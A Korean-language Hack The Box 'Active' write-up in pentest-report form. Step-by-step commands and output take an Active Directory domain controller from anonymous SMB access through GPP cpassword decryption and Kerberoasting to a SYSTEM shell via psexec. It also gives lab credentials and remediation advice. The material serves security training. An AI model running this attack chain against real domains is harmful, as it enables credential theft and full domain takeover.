---
title: HTB_ACTIVE_AD
date: 2026-12-21 10:00:00 +0900
categories:
  - HTB
  - Report
tags:
  - active-directory
  - kerberoasting
  - gpp-cpassword
toc: true
---

대상 IP: 10.129.156.155

도메인: active.htb

날짜: 2026.12.21

---

## 1.0 Report – High-Level Summary

대상 `10.129.156.155`(호스트명 **DC**, 도메인 **active.htb**)는 Active Directory 도메인 컨트롤러이며, **크리덴셜 없이 시작**하여 **도메인 관리자(SYSTEM) 권한까지 완전 장악**하였다. 침투는 서로 연결된 3개의 설정 오류를 체인으로 악용해 이루어졌다.

1. **익명 SMB 접근 허용** — `Replication` 공유(SYSVOL 복제본)가 인증 없이 읽기(READ) 가능했다.
2. **GPP cpassword 유출** — 공유 내 `Groups.xml`에 그룹 정책 기본설정(GPP)으로 설정된 서비스 계정 `SVC_TGS`의 암호가 저장되어 있었고, MSDN에 공개된 AES 키로 복호화되어 있기 때문에 쉽게 평문 자격 증명을 획득했다.
3. **특권 계정의 Kerberoasting** — `Administrator` 계정에 SPN이 설정되어 있어 도메인 사용자 권한으로 TGS를 요청·크랙할 수 있었고, 약한 암호로 인해 오프라인에서 평문이 복구되었다.

최종적으로 복구한 Administrator 평문 암호로 DC에 원격 접속(`psexec`)하여 `NT AUTHORITY\SYSTEM` 쉘을 획득하고 user·root 플래그를 모두 확보하였다.

### 1.1 Report – Recommendations

| 취약점 | 조치 방안 |
| --- | --- |
| 익명(null session) SMB 접근 허용 (`Replication` READ) | 익명/게스트 SMB 세션 비활성화, 공유 ACL을 최소 권한 원칙으로 재구성 |
| SYSVOL 내 GPP cpassword 평문 유출 (MS14-025 / CVE-2014-1812) | MS14-025 보안 패치 적용, SYSVOL에서 cpassword 포함 GPP 전면 제거, 로컬 계정 암호 관리는 **LAPS**로 전환 |
| 특권 계정(Administrator)에 SPN 설정 → Kerberoastable | 특권/관리자 계정에 SPN 부여 금지, 서비스는 **gMSA(Group Managed Service Account)** 로 운영 |
| 약한 서비스 계정 암호 (rockyou 사전으로 수초 내 크랙) | 25자 이상 랜덤 암호 정책, Kerberos **AES 암호화(etype 17/18) 강제**, 주기적 교체 |

---

## 2.0 Report – Methodologies

본 평가는 정보 수집(Information Gathering) → 서비스 열거(Service Enumeration) → 침투(Penetration) 순의 표준 방법론에 따라 수행하였다.

### 2.1 Report – Information Gathering

#### 전체 포트 스캔

```bash
# 빠른 스캔
nmap -p- --min-rate=5000 -T4 -oN nmap/scan01.txt 10.129.156.155
```

```text
# 빠른 스캔 결과
53,88,135,139,389,445,464,593,636,3268,3269,5722,47001,49152+ (동적 RPC)
```

#### 서비스/스크립트 정밀 스캔

```bash
# 정밀 스캔
nmap -sC -sV -p 53,88,135,389,445,464,593,636,3268,5722,47001 -oN nmap/scan02.txt 10.129.156.155
```

```text
# 정밀 스캔 결과
PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Microsoft DNS 6.1.7601 (Windows Server 2008 R2 SP1)
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-12-22 22:27:35Z)
135/tcp   open  msrpc         Microsoft Windows RPC
389/tcp   open  ldap          Microsoft Windows AD LDAP (Domain: active.htb, Site: Default-First-Site-Name)
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  tcpwrapped
3268/tcp  open  ldap          Microsoft Windows AD LDAP (Domain: active.htb)
5722/tcp  open  msrpc         Microsoft Windows RPC
47001/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)

Host script results:
|_clock-skew: 1s
| smb2-security-mode: Message signing enabled and required
Service Info: Host: DC; OS: Windows Server 2008 R2 SP1
```
#### Analysis 

| PORT  | STATE | SERVICE       | VERSION                                                                                     |
| ----- | ----- | ------------- | ------------------------------------------------------------------------------------------- |
| 53    | open  | domain        | Microsoft DNS 6.1.7601 (IDB15D39)                                                           |
| 88    | open  | kerberos-sec  | Microsoft Windows Kerberos                                                                  |
| 135   | open  | msrpc         | Microsoft Windows RPC                                                                       |
| 389   | open  | ldap          | Microsoft Windows Active Directory LDAP (Domain: active.htb, Site: Default-First-Site-Name) |
| 445   | open  | microsoft-ds? |                                                                                             |
| 464   | open  | kpasswd5?     |                                                                                             |
| 593   | open  | ncacn_http    | Microsoft Windows RPC over HTTP 1.0                                                         |
| 636   | open  | tcpwrapped    |                                                                                             |
| 3268  | open  | ldap          | Microsoft Windows Active Directory LDAP (Domain: active.htb, Site: Default-First-Site-Name) |
| 5722  | open  | msrpc         | Microsoft Windows RPC                                                                       |
| 47001 | open  | http          | Microsoft HTTPAPI httpd 3.0 (SSDP/UPnP)                                                     |

> 열린 포트 조합이 **88(Kerberos) + 389/3268(LDAP) + 445(SMB) + 464(kpasswd) + 53(DNS)** 로 전형적인 **Active Directory 도메인 컨트롤러(DC)** 으로 판단했다. 또한 스캔 결과에서 **도메인명 `active.htb`**과 **호스트명 `DC`**, **OS: Windows Server 2008 R2 SP1** 을 확인했다. 445번 포트 open으로 인증 없는 SMB 열거를 우선 수행하기로 했다.

### 2.2 Report – Service Enumeration

#### 1. SMB 공유 익명 열거

```bash
# null session으로 공유 목록 확인
crackmapexec smb 10.129.156.155 -u '' -p '' --shares
```

> 옵션 설명
> `-u '' -p ''` 는 사용자명과 암호를 모두 빈 값으로 처리.(null 인증) 
> `--shares` 는 접근 가능한 공유와 각 공유의 권한(READ/WRITE)을 출력.

```text
# 결과
SMB  10.129.156.155  445  DC  [*] Windows 7 / Server 2008 R2 Build 7601 x64 (name:DC) (domain:active.htb) (signing:True) (SMBv1:False)
SMB  10.129.156.155  445  DC  [+] active.htb\:
SMB  10.129.156.155  445  DC  [+] Enumerated shares
SMB  10.129.156.155  445  DC  Share           Permissions   Remark
SMB  10.129.156.155  445  DC  -----           -----------   ------
SMB  10.129.156.155  445  DC  ADMIN$                        Remote Admin
SMB  10.129.156.155  445  DC  C$                            Default share
SMB  10.129.156.155  445  DC  IPC$                          Remote IPC
SMB  10.129.156.155  445  DC  NETLOGON                      Logon server share
SMB  10.129.156.155  445  DC  Replication     READ  <--[익명 READ 가능]
SMB  10.129.156.155  445  DC  SYSVOL                        Logon server share
SMB  10.129.156.155  445  DC  Users
```

> **분석**
> **`Replication`** 이 **익명 READ** 로 노출되어 있다. `Replication`은 **SYSVOL의 복제본**으로, 도메인 전체에 배포되는 그룹 정책(Group Policy) 들어있는 파일이다. 따라서 익명 접속 후 `Replication`을 살펴보도록 하겠다.
> 레퍼런스: https://learn.microsoft.com/en-us/Windows/Win32/vss/backing-up-and-restoring-an-frs-replicated-sysvol-folder

#### 2. Replication 공유 재귀 다운로드

```bash
# 익명 접속 후 공유 전체 로컬 재귀 다운로드
smbclient //10.129.156.155/Replication -N -c "recurse ON; prompt OFF; mget *"
```

> 옵션 설명
> `-N` : 암호 입력 없이(익명) 접속  
> `-c "..."` : 명령 일괄 실행
> `recurse ON` : 하위 디렉토리까지 탐색  
> `prompt OFF` : 파일별 확인 질문 생략
> `mget *` : 전체 다운로드.

```text
# 결과
Anonymous login successful
(하위 폴더 포함 전체 파일이 현재 디렉토리로 다운로드됨)
```

> 수동으로 폴더를 하나씩 탐색하는 대신 공유를 통째로 내려받아 로컬에서 `find`·`grep`으로 검색했다.

#### 3. GPP 설정 파일(Groups.xml) 탐색

```bash
# xml 파일 검색
find . -name "*.xml"
```

```text
# 결과
./active.htb/Policies/{31B2F340-016D-11D2-945F-00C04FB984F9}/MACHINE/Preferences/Groups/Groups.xml
```

```bash
# .xml 본문 확인
cat ./active.htb/Policies/{31B2F340-016D-11D2-945F-00C04FB984F9}/MACHINE/Preferences/Groups/Groups.xml
```

```xml
# 결과
<?xml version="1.0" encoding="utf-8"?>
<Groups clsid="{3125E937-EB16-4b4c-9934-544FC6D24D26}">
  <User clsid="{DF5F1855-51E5-4d24-8B1A-D9BDE98BA1D1}" name="active.htb\SVC_TGS" ...>
    <Properties action="U" ... description=""
      cpassword="edBSHOwhZLTjt/QS9FeIcJ83mjWA98gw9guKOhJOdcqh+ZGMeXOsQbCpZ3xUjTLfCuNH8pG5aSVYdYw/NglVmQ"
      ... userName="active.htb\SVC_TGS"/>
  </User>
</Groups>
```

> **분석**
> `Groups.xml` 의 `cpassword` 에 서비스 계정 **`SVC_TGS`** 의 암호가 저장되어 있는 것을 확인했다. *GPP(Group Policy Preference)의 `cpassword`는 AES-256으로 암호화되지만 **Microsoft가 해당 복호화 키를 공식 문서에 공개(MS14-025) 했기 때문에 복호화로 평문을 얻을 수 있다.(이 부분은 AI검색을 통해 확인)**

#### 4. GPP cpassword 복호화

```bash
# cpassword 복호화
gpp-decrypt "edBSHOwhZLTjt/QS9FeIcJ83mjWA98gw9guKOhJOdcqh+ZGMeXOsQbCpZ3xUjTLfCuNH8pG5aSVYdYw/NglVmQ"
```

```text
# 결과
GPPstillStandingStrong2k18
```

> 복호화 결과 **`SVC_TGS : GPPstillStandingStrong2k18`** 라는 자격증명 1개를 확보했다. 따라서 인증되지 않은 사용자에서 인증된 도메인 사용자로 전환하여 서비스 열거를 계속 진행하겠다.

#### 5. 크리덴셜 검증 및 사용자 열거

```bash
# SMB 접속 시도
crackmapexec smb 10.129.156.155 -u SVC_TGS -p 'GPPstillStandingStrong2k18'
```

```text
# 결과
SMB  10.129.156.155  445  DC  [+] active.htb\SVC_TGS:GPPstillStandingStrong2k18   (유효)
```

```bash
# 도메인 사용자 열거
crackmapexec smb 10.129.156.155 -u SVC_TGS -p 'GPPstillStandingStrong2k18' --users
```

```text
# 결과
active.htb\SVC_TGS          badpwdcount: 0  desc:
active.htb\krbtgt          badpwdcount: 0  desc: Key Distribution Center Service Account
active.htb\Guest           badpwdcount: 0  desc: Built-in account for guest access
active.htb\Administrator   badpwdcount: 0  desc: Built-in account for administering the computer/domain
```

> **분석**
> 자격 증명이 유효함을 확인. 계정명 **`SVC_TGS`** 에서 `TGS`(Ticket Granting Service)가 추측된다. 따라서 다음으로는 **Kerberoasting**을 진행하였다.

#### 6. Kerberoasting — SPN 계정 TGS 요청

```bash
# 명령 — SPN이 설정된 계정의 TGS 해시 요청
impacket-GetUserSPNs active.htb/SVC_TGS:'GPPstillStandingStrong2k18' -dc-ip 10.129.156.155 -request
```

```text
# 결과
ServicePrincipalName  Name           MemberOf                                                  Delegation
--------------------  -------------  --------------------------------------------------------  ----------
active/CIFS:445       Administrator  CN=Group Policy Creator Owners,CN=Users,DC=active,DC=htb

$krb5tgs$23$*Administrator$ACTIVE.HTB$active.htb/Administrator*$4d5d2f67...(생략)...cb71c9
```

> 옵션 설명
> `도메인/계정:암호` : impacket 인증 형식
> `-dc-ip` : domain controller 지정
> `-request` : SPN 목록에 TGS 티켓도 요청, 크랙 가능한 해시를 추출

> **분석**
> SPN이 **`Administrator`** 계정에 설정되어 있었다. 따라서 횡적 이동 없이 곧바로 도메인 장악 경로를 확인했으며 획득한 `$krb5tgs$23$`(etype 23, RC4) 해시는 Administrator 암호로 암호화되어 있어 오프라인 사전 공격이 가능하다.

#### 7. TGS 해시 오프라인 크랙

```bash
# hashcat으로 TGS 해시 크랙(mode 13100)
hashcat -m 13100 tgs.hash /usr/share/wordlists/rockyou.txt
```

```text
# 결과
Status...........: Cracked
$krb5tgs$23$*Administrator$ACTIVE.HTB$...:Ticketmaster1968
```

> 옵션 설명
> `-m 13100` : Kerberos 5 TGS-REP(etype 23, RC4-HMAC) 해시 모드. 해시 접두사 `$krb5tgs$23$` 에 대응한다.

> **분석**
> rockyou 사전으로 **`Administrator : Ticketmaster1968`** 평문 암호를 복구하였다. Administrator 평문을 확보했으므로 침투 단계로 진행한다.

#### Analysis (종합)

| VERSION                    | 취약점                       | CVE                      | 비고                               |
| -------------------------- | ------------------------- | ------------------------ | -------------------------------- |
| Windows Server 2008 R2 SP1 | GPP cpassword 평문 유출       | CVE-2014-1812 (MS14-025) | SYSVOL 복제본의 익명 READ와 결합되어 심각도 상승 |
| AD (Kerberos)              | Kerberoasting (특권 계정 SPN) | 설정 오류(미CVE)              | 약한 암호로 오프라인 크랙 성공                |

**CVE-2014-1812 (MS14-025)**
- Description: 
	그룹 정책 기본설정(GPP)으로 배포되는 자격 증명이 SYSVOL에 저장될 때 Microsoft가 공개한 고정 AES 키로 복호화 가능하여 암호가 사실상 평문으로 노출된다.
- Prerequisites: 
	SYSVOL(또는 그 복제본)에 대한 읽기 접근 — 본 머신에서는 `Replication` 공유의 **익명 READ** 로 충족됨.
- Reference: 
	Microsoft Security Bulletin MS14-025
	https://nvd.nist.gov/vuln/detail/CVE-2014-1812

### 2.3 Report – Penetration

**Vulnerability Exploited:**
- 익명 SMB 접근 → GPP cpassword 유출(MS14-025) → 특권 계정 Kerberoasting

**System Vulnerable:**
- 10.129.156.155 (DC, active.htb, Windows Server 2008 R2 SP1)

**Vulnerability Explanation:**
- 인증 없이 읽을 수 있는 SYSVOL 복제본에 GPP 암호가 평문 복구 가능한 형태로 저장되어 초기 자격 증명을 확보했고 관리자 계정에 SPN이 설정되어 있어 해당 자격 증명으로 관리자 TGS를 요청하고 복호화함으로써 도메인 관리자 암호를 획득하였다.

**Privilege Escalation Vulnerability:**
- 별도의 로컬 권한 상승은 필요하지 않았다. Kerberoasting 대상이 이미 **도메인 관리자 계정** 이라 평문 암호 확보가 도메인 장악과 동일했다. `psexec`는 ADMIN$ 공유에 서비스를 생성, 실행하므로 Administrator 권한으로 접속 시 `NT AUTHORITY\SYSTEM` 셸을 가다.

**Vulnerability Fix:**
- MS14-025 패치 적용 및 SYSVOL 내 GPP cpassword 제거(LAPS 전환), 익명 SMB 비활성화, 특권 계정 SPN 제거(gMSA 사용), 강력한 암호·AES 강제.

**Severity (CVSS v3.1에 근거):**
- `AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H` → **10.0 (Critical)**
- 네트워크에서 인증 없이(PR:N) 접근 가능하고, 단일 호스트를 넘어 도메인 전체로 영향이 확장(S:C)되며 기밀성·무결성·가용성에 완전한 영향을 미침.

#### 초기 침투 (Initial Access)

```bash
# Administrator로 원격 접속
impacket-psexec active.htb/Administrator:'Ticketmaster1968'@10.129.156.155
```

```text
# 결과(권한 확인)
C:\Windows\system32> whoami
nt authority\system
```

```cmd
# user flag, root flag 확인
C:\Users\SVC_TGS\Desktop> type user.txt
C:\Users\Administrator\Desktop> type root.txt
```

```
# 결과
user.txt : <user flag 값>
root.txt : <root flag 값>
```

> **분석**
> `psexec` 접속 후 `whoami` 결과가 `nt authority\system`으로 Windows 최고 권한(SYSTEM) 셸을 확보하였다. SYSTEM 권한으로 user, root flag를 읽어 침투를 완료했다.

#### 권한 상승 (Privilege Escalation)

본 머신에서는 별도의 로컬 권한 상승 단계가 존재하지 않는다. Kerberoasting으로 획득한 계정이 Administrator(도메인 관리자)였고, `psexec`가 SYSTEM 셸을 확보했기 때문이다. 

**Proof:**

```
whoami : nt authority\system
root.txt : <root flag 값>
```

### 2.4 Report – House Cleaning

`impacket-psexec`가 대상 `C:\Windows\`에 생성한 임시 바이너리를 확인하고 제거하였다.

#### 잔존물 확인

```cmd
# 최근 생성된 실행 파일 확인 (날짜순)
dir C:\Windows\*.exe /od
```

```
# 결과 -실행 파일 2개 식별
23/12/2026  01:01   56,320  RGpoSrLh.exe
23/12/2026  01:03   56,320  LhqgBzQH.exe
```

> psexec 접속 시 생성된 임의의 실행 파일로, 생성 날짜와 파일명, 크기(56,320 bytes)로 보아 침투 과정의 잔존물임을 확인했다.

#### 제거

```cmd
# 연결 서비스 중지, 삭제 후 실행 파일 제거
sc stop <service>
sc delete <service>
del C:\Windows\RGpoSrLh.exe
del C:\Windows\LhqgBzQH.exe
```

> 잔존 서비스 및 바이너리를 제거하고 `dir`로 재확인하여 침투 흔적을 정리하였다. 

---

## Debrief (참고용)

### Active Directory 기초

Active Directory는 윈도우 환경에서 사용자, 컴퓨터, 권한, 정책을 **중앙에서 통합 관리**하는 시스템이다. 개별 PC마다 계정을 관리하는 대신, **도메인 컨트롤러(DC)** 가 로그인 인증, 정책 배포, 계정 DB(NTDS.dit)를 책임진다. 따라서 침투의 최종 목표는 **DC 장악 = 도메인 관리자(DA) 권한 획득**이다. 포트 스캔에서 88(Kerberos)·389(LDAP)·445(SMB)가 함께 보이면 그 호스트는 DC라고 판단한다.

**이름/식별자 형식:** `active.htb\SVC_TGS`에서 `active.htb`는 도메인(소속), `SVC_TGS`는 계정(본인)이다. 도구마다 사용하는 양식이 달라 헷갈릴 수 있다.
- Windows `도메인\계정` 
- impacket `도메인/계정:암호@대상IP` 
- UPN `계정@도메인`

### 공격 전개 방향

```text
[무인증] 445 열림 → 익명 SMB로 정보 수집
   → Replication(SYSVOL 복제본) READ 발견
   → SYSVOL/xml 확인(이유는 아래 설명)
   → Groups.xml의 cpassword 획득
[크리덴셜 1개] gpp-decrypt → SVC_TGS 평문
   → 계정명이 '서비스 계정'을 암시 → Kerberoasting
[특권 해시] GetUserSPNs → Administrator TGS → hashcat 크랙
[도메인 장악] psexec → SYSTEM → 플래그
```

**인증 없는 상태에서 정보를 최대한 수집 → 유효한 자격 증명 1개를 확보 → 확보한 자격 증명으로 더 높은 권한 획득**

### .xml 을 찾는 이유(중요)

- **AD는 그룹 정책(Group Policy)을 도메인 내 모든 컴퓨터에 적용한다.** 그러기 위해 정책 파일은 모든 도메인 구성원에게 읽혀야 한다. 그래서 SYSVOL과 복제본 `Replication`은 구조상 읽기 권한이 넓다. 
- **GPP는 설정을 xml로 저장.** 관리자는 그룹 정책 기본설정(GPP)으로 로컬 계정 생성, 서비스 계정 암호 설정과 같은 작업을 할 수 있고, 이 설정들은 `Groups.xml`, `Services.xml`, `ScheduledTasks.xml` 등 **xml 파일**로 SYSVOL에 배포된다. 
- .`xml` 안의 `cpassword`는 AES로 암호화되지만 Microsoft가 복호화 키를 공개(MS14-025)했기 때문에 누구나 복호화할 수 있다. 
